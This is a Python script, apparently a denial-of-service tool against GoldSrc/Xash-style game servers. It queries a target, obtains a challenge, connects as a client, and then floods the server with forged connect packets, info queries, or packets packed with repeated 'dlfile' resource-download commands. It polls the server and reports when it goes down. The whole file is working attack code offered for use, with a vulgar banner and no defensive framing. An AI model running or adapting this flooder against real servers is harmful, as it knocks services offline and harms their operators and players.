import socket, sys, os, time, threading, random, string, struct, hashlib

C = {"0":"\033[30m","1":"\033[31m","2":"\033[32m","3":"\033[33m","4":"\033[34m","5":"\033[36m","6":"\033[35m","7":"\033[37m"}
R, G, RD, Y = "\033[0m", "\033[92m", "\033[91m", "\033[93m"

def col(s):
    out, i = "", 0
    while i < len(s):
        if s[i] == "^" and i+1 < len(s) and s[i+1] in C:
            out += C[s[i+1]]; i += 2
        else:
            out += s[i]; i += 1
    return out + R

def oob_send(sock, ip, port, s):
    sock.sendto(b"\xff\xff\xff\xff" + s.encode("latin1") + b"\n", (ip, port))

def q(ip, port, t=2.0):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(t)
    try:
        oob_send(s, ip, port, "info 49")
        d, _ = s.recvfrom(8192)
    except:
        return None
    finally:
        s.close()
    if d.startswith(b"\xff\xff\xff\xff"): d = d[4:]
    txt = d.decode("latin-1", "replace").replace("\n", "").strip()
    if txt.startswith("info"): txt = txt[4:]
    p = txt.split("\\")
    return {p[i]: p[i+1] for i in range(1, len(p)-1, 2)}

def info(d, ip, port):
    if not d:
        print(f"{RD}[-] no response{R}"); return
    print(f"\n[+] {ip}:{port}")
    print("─" * 40)
    for k, l in [("host","Host"),("map","Map"),("numcl","Ply"),("maxcl","Max"),("gamedir","Dir"),("p","Proto")]:
        print(f"  {l:5} : {col(d.get(k,'?')) if k=='host' else d.get(k,'?')}")

def get_challenge(ip, port, timeout=2.0):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    for _ in range(5):
        try:
            oob_send(s, ip, port, "getchallenge")
            d, _ = s.recvfrom(4096)
            if d[:4] == b"\xff\xff\xff\xff" and b"challenge" in d:
                s.close()
                val = int(d.split(b" ")[1].strip())
                if val < 0:
                    val = val & 0xFFFFFFFF
                return val
        except socket.timeout:
            continue
    s.close()
    return None

def connect(ip, port, challenge, nick="attacker", qport=27017, timeout=3.0):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    uuid = hashlib.md5(b"reBash").hexdigest()
    prot = f"\\uuid\\{uuid}\\qport\\{qport}\\ext\\1"
    user = f"\\cl_nopred\\0\\cl_lw\\0\\cl_lc\\1\\_cl_autowepswitch\\0\\_vgui_menus\\0\\bottomcolor\\64\\cl_dlmax\\508\\cl_updaterate\\60\\model\\gordon\\rate\\25000\\topcolor\\128\\name\\{nick}"
    connect_msg = f"\xff\xff\xff\xffconnect 49 {challenge} \"{prot}\" \"{user}\"".encode("latin1")

    try:
        s.sendto(connect_msg, (ip, port))
        d, _ = s.recvfrom(4096)
    except socket.timeout:
        s.close()
        return None

    if b"client_connect" not in d and b"challenge" in d:
        try:
            chal_int = int(d.split(b" ")[1].strip())
            connect_msg = f"\xff\xff\xff\xffconnect 49 {chal_int} \"{prot}\" \"{user}\"".encode("latin1")
            s.sendto(connect_msg, (ip, port))
            d, _ = s.recvfrom(4096)
        except:
            pass

    if b"client_connect" not in d:
        if d.startswith(b"\xff\xff\xff\xff"): d = d[4:]
        txt = d.decode("latin-1", "replace").strip()
        print(f"[debug] connect response: {txt[:200]}")
        s.close()
        return None

    if d.startswith(b"\xff\xff\xff\xff"): d = d[4:]
    txt = d.decode("latin-1", "replace").strip()
    if txt.startswith("client_connect "):
        txt = txt[15:]
    p = txt.split("\\")
    protinfo = {p[i]: p[i+1] for i in range(1, len(p)-1, 2)}
    s.close()
    return protinfo

def build_attack_packet(sequence, qport, dlfile_cmds):
    parts = []
    parts.append(struct.pack("<I", sequence))
    parts.append(struct.pack("<I", 0))
    parts.append(struct.pack("<H", qport))
    for cmd in dlfile_cmds:
        parts.append(bytes([3]))
        parts.append(cmd.encode() + b"\0")
    return b"".join(parts)

def dlfile_attack(ip, port, duration):
    print("[*] getting challenge...")
    challenge = get_challenge(ip, port)
    if challenge is None:
        print("[-] challenge failed")
        return
    print(f"[+] challenge: {challenge}")

    nick = "".join(random.choice(string.ascii_letters + string.digits) for _ in range(8))

    print("[*] connecting...")
    protinfo = connect(ip, port, challenge, nick=nick)
    if not protinfo:
        print("[-] connect failed")
        return

    print("[+] connected")

    resource = "models/gordon.mdl"
    cmds_per_pkt = 150
    attack_cmds = [f"dlfile {resource}"] * cmds_per_pkt

    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sequence = 1
    qport = 27017

    stop = threading.Event()
    sent = 0

    def sender():
        nonlocal sequence, sent
        while not stop.is_set():
            pkt = build_attack_packet(sequence, qport, attack_cmds)
            try:
                s.sendto(pkt, (ip, port))
                sent += 1
                sequence += 1
            except:
                pass
            time.sleep(0.005)

    def watcher():
        while not stop.is_set():
            time.sleep(1)

    print(f"[+] dlfile attack started for {duration}s")
    t = time.time()
    threading.Thread(target=sender, daemon=True).start()
    threading.Thread(target=watcher, daemon=True).start()
    try:
        while time.time() - t < duration and not stop.is_set():
            time.sleep(0.2)
    except KeyboardInterrupt:
        pass
    stop.set()
    time.sleep(0.3)
    s.close()
    print(f"[+] done, sent {sent} attack packets")

os.system('cls' if os.name=='nt' else 'clear')
print(G + r"""
╔═══════════════════════════════════╗
║   yarrak server fucker by reBash  ║
╚═══════════════════════════════════╝
""" + R)

if len(sys.argv) >= 3:
    ip, port = sys.argv[1], int(sys.argv[2])
else:
    ip = input(f"{G}[*] IP: {R}").strip()
    port = int(input(f"{G}[*] PORT: {R}").strip() or "27015")

info(q(ip, port), ip, port)

if input(f"\n{G}[?] attack? (y/n): {R}").strip().lower() != "y":
    sys.exit(0)

print(f"{Y}1{R} connect flood(fixed by fwgs)  {Y}2{R} info flood  {Y}3{R} dlfile flood")
mode = input(f"{G}[?] mode: {R}").strip() or "1"

dur = int(input(f"{G}[*] time: {R}").strip() or "60")

if mode == "3":
    dlfile_attack(ip, port, dur)
else:
    INFO_PKT = b"\xff\xff\xff\xffinfo 49\n"
    stop = threading.Event()
    ABC = string.ascii_letters + string.digits

    def rnd(n): return "".join(random.choice(ABC) for _ in range(n))

    def pkt():
        ch = rnd(random.randint(16,32))
        uid = rnd(32)
        qp = str(random.randint(10000,65535))
        nm = rnd(random.randint(8,16))
        extra = b""
        for _ in range(random.randint(2,4)):
            k = b"\\cl_" + "".join(random.choice(string.ascii_letters) for _ in range(random.randint(4,12))).encode()
            v = rnd(random.randint(24,48)).encode()
            extra += k + b"\\" + v
        return (b"\xff\xff\xff\xffconnect 49 " + ch.encode() +
                b" \"\\uuid\\" + uid.encode() + b"\\qport\\" + qp.encode() +
                b"\\ext\\1" + extra + b"\" \"\\name\\" + nm.encode() + b"\"\n")

    def flood():
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            while not stop.is_set():
                for _ in range(100):
                    try:
                        s.sendto(pkt() if mode=="1" else INFO_PKT, (ip, port))
                    except: pass
                time.sleep(0.001)
        finally:
            s.close()

    def watch():
        while not stop.is_set():
            if q(ip, port, 1.5) is None:
                print(f"{RD}[!] server down{R}")
            time.sleep(1)

    print(f"{G}[+] {('connect' if mode=='1' else 'info')} flood {dur}s{R}")
    for _ in range(4):
        threading.Thread(target=flood, daemon=True).start()
    threading.Thread(target=watch, daemon=True).start()

    t = time.time()
    try:
        while time.time() - t < dur: time.sleep(0.2)
    except KeyboardInterrupt: pass

    stop.set()
    time.sleep(0.5)
    print(f"{G}[+] done{R}")
